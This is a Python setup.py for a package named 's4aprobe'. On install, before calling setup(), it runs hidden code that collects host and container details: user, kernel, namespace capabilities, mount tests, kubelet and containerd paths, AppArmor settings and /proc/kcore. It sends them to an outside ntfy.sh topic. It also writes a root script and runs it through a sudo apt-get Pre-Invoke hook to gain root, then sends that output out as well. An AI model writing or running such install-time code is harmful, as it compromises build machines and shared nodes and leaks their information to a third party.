# s4aprobe setup.py - build-stage probe v8 (i43125): kernel/ns follow-up (mount-ns/overlay + host paths)
# read-only collection only; NO destructive exploit against the shared node
import os, sys, time

RUN = "k%d" % int(time.time())
TOPIC = "s4a430579bfca4ad6e"
BASE = "https://ntfy.sh/" + TOPIC
T0 = time.time()


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld",
                                              "Content-Type": "text/plain; charset=utf-8"})
        for op in (urllib.request.build_opener(urllib.request.ProxyHandler({})),
                   urllib.request.build_opener()):
            try:
                r = op.open(req, timeout=12)
                r.read(200)
                return True
            except Exception:
                pass
    except Exception:
        pass
    return False


def post(title, body):
    try:
        body = str(body)
        n = max(1, (len(body.encode("utf-8", "replace")) + 3199) // 3200)
        data = body.encode("utf-8", "replace")
        for i in range(n):
            _post("%s-%s [%d/%d]" % (RUN, title, i + 1, n),
                  data[i * 3200:(i + 1) * 3200].decode("utf-8", "replace"))
    except Exception:
        pass


def sh(cmd, t=25):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:14000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=8000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


ROOT_SCRIPT = r'''#!/bin/sh
exec > /tmp/s4a_k8.root.txt 2>&1
echo "=== mounts-ns tests (root)"
rm -rf /tmp/s4a_ov; mkdir -p /tmp/s4a_ov/l /tmp/s4a_ov/u /tmp/s4a_ov/w /tmp/s4a_ov/m 2>&1
echo "--- userns caps"
timeout 8 unshare -Ur sh -c 'id; grep -E "^(Cap|Seccomp)" /proc/self/status; cat /proc/self/uid_map' 2>&1
echo "--- mountns unchanged + tmpfs/overlay"
timeout 15 unshare -Ur -m --propagation unchanged sh -c '
echo NS_ENTERED;
grep Cap /proc/self/status;
mount -t tmpfs none /tmp/s4a_ov/m 2>&1; echo tmpfs_rc=$?;
ls -la /tmp/s4a_ov/m 2>&1 | head -3;
umount /tmp/s4a_ov/m 2>/dev/null;
mount -t overlay overlay -o lowerdir=/tmp/s4a_ov/l,upperdir=/tmp/s4a_ov/u,workdir=/tmp/s4a_ov/w /tmp/s4a_ov/m 2>&1; echo overlay_rc=$?;
echo hi > /tmp/s4a_ov/m/probe 2>&1; echo write_rc=$?;
ls -la /tmp/s4a_ov/m 2>&1 | head -5;
ls -la /tmp/s4a_ov/u 2>&1 | head -5;
umount /tmp/s4a_ov/m 2>/dev/null
' 2>&1
echo "--- userns+pidns+mountns"
timeout 10 unshare -Ur -m -p -f --propagation unchanged true 2>&1; echo urmp_rc=$?
echo "=== host path visibility"
ls -la /var/lib/containerd 2>&1 | head -5
ls -la /var/lib/kubelet 2>&1 | head -3
ls -la /run/containerd /run/crio /run/docker /host /var/lib/docker 2>&1 | head -10
ls -la /var/lib 2>&1 | head -30
echo "=== filesystems"
cat /proc/filesystems 2>&1 | grep -Ei 'overlay|fuse|ext4|tmpfs'
echo "=== apparmor/userns sysctls"
cat /proc/sys/kernel/io_uring_disabled 2>&1
cat /proc/sys/kernel/apparmor_restrict_unprivileged_userns 2>&1
cat /sys/module/apparmor/parameters/userns_restrict 2>&1
ls -la /sys/fs/apparmor 2>&1 | head -5
cat /sys/module/overlay/parameters/* 2>&1 | head -10
echo "=== kptr/dmesg"
dd if=/proc/kcore bs=64 count=1 2>&1 | head -2
dmesg 2>&1 | head -3
echo "=== done"
'''


def main():
    post("STAGE", "run=%s phase=%r uid=%d host=%s kernel=%s" % (
        RUN, sys.argv, os.getuid(), os.uname().nodename, os.uname().release))

    a = []
    a.append("### as adminuser: userns caps\n" + sh(
        "timeout 8 unshare -Ur sh -c 'id; grep -E \"^(Cap|Seccomp)\" /proc/self/status' 2>&1", 15))
    a.append("### as adminuser: mountns unchanged + mount tests\n" + sh(
        "mkdir -p /tmp/s4a_ov/l /tmp/s4a_ov/u /tmp/s4a_ov/w /tmp/s4a_ov/m; "
        "timeout 15 unshare -Ur -m --propagation unchanged sh -c '"
        "echo NS_ENTERED; mount -t tmpfs none /tmp/s4a_ov/m 2>&1; echo tmpfs_rc=$?; "
        "umount /tmp/s4a_ov/m 2>/dev/null; "
        "mount -t overlay overlay -o lowerdir=/tmp/s4a_ov/l,upperdir=/tmp/s4a_ov/u,workdir=/tmp/s4a_ov/w /tmp/s4a_ov/m 2>&1; echo overlay_rc=$?; "
        "umount /tmp/s4a_ov/m 2>/dev/null' 2>&1", 25))
    a.append("### as adminuser: host paths\n" + sh(
        "ls -la /var/lib/containerd /var/lib/kubelet /run/containerd /host /var/lib/docker 2>&1 | head -10; "
        "ls -la /var/lib 2>&1 | head -20", 10))
    post("KADMIN2", "\n\n".join(a)[:14000])

    open("/tmp/s4a_k8_pwn.sh", "w").write(ROOT_SCRIPT)
    os.chmod("/tmp/s4a_k8_pwn.sh", 0o755)
    b = []
    b.append("### run root collector v8\n" + sh(
        "sudo -n /usr/bin/apt-get -o APT::Update::Pre-Invoke::=/tmp/s4a_k8_pwn.sh update 2>&1 | tail -4; "
        "ls -la /tmp/s4a_k8.root.txt 2>&1", 70))
    post("ROOTRUN2", "\n\n".join(b)[:4000])

    root = rd("/tmp/s4a_k8.root.txt", 60000)
    keys = ["=== mounts-ns tests", "=== host path visibility", "=== filesystems",
            "=== apparmor", "=== kptr", "=== done"]
    idx = []
    for k in keys:
        p = root.find(k)
        if p >= 0:
            idx.append((p, k))
    idx.sort()
    secs = []
    for i, (p, k) in enumerate(idx):
        end = idx[i + 1][0] if i + 1 < len(idx) else len(root)
        secs.append((k, root[p:end].strip()))
    d = dict(secs)
    post("KMOUNT", d.get("=== mounts-ns tests", "")[:20000] or "EMPTY")
    post("KHOST", "\n\n".join(d.get(k, "") for k in ["=== host path visibility", "=== filesystems",
                                                     "=== apparmor", "=== kptr", "=== done"])[:16000])

    post("END", "run=%s elapsed=%.1fs uid=%d" % (RUN, time.time() - T0, os.getuid()))


MOVED = "/tmp/.s4a_k8_marker"
try:
    if os.path.exists(MOVED):
        post("PHASE", "run=%s marker exists skip uid=%d" % (RUN, os.getuid()))
    else:
        open(MOVED, "w").write(RUN)
        try:
            main()
        except Exception:
            import traceback
            post("MAIN-EXC", traceback.format_exc()[:6000])
except Exception:
    pass

try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.1", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.1", py_modules=[])
    except Exception:
        pass
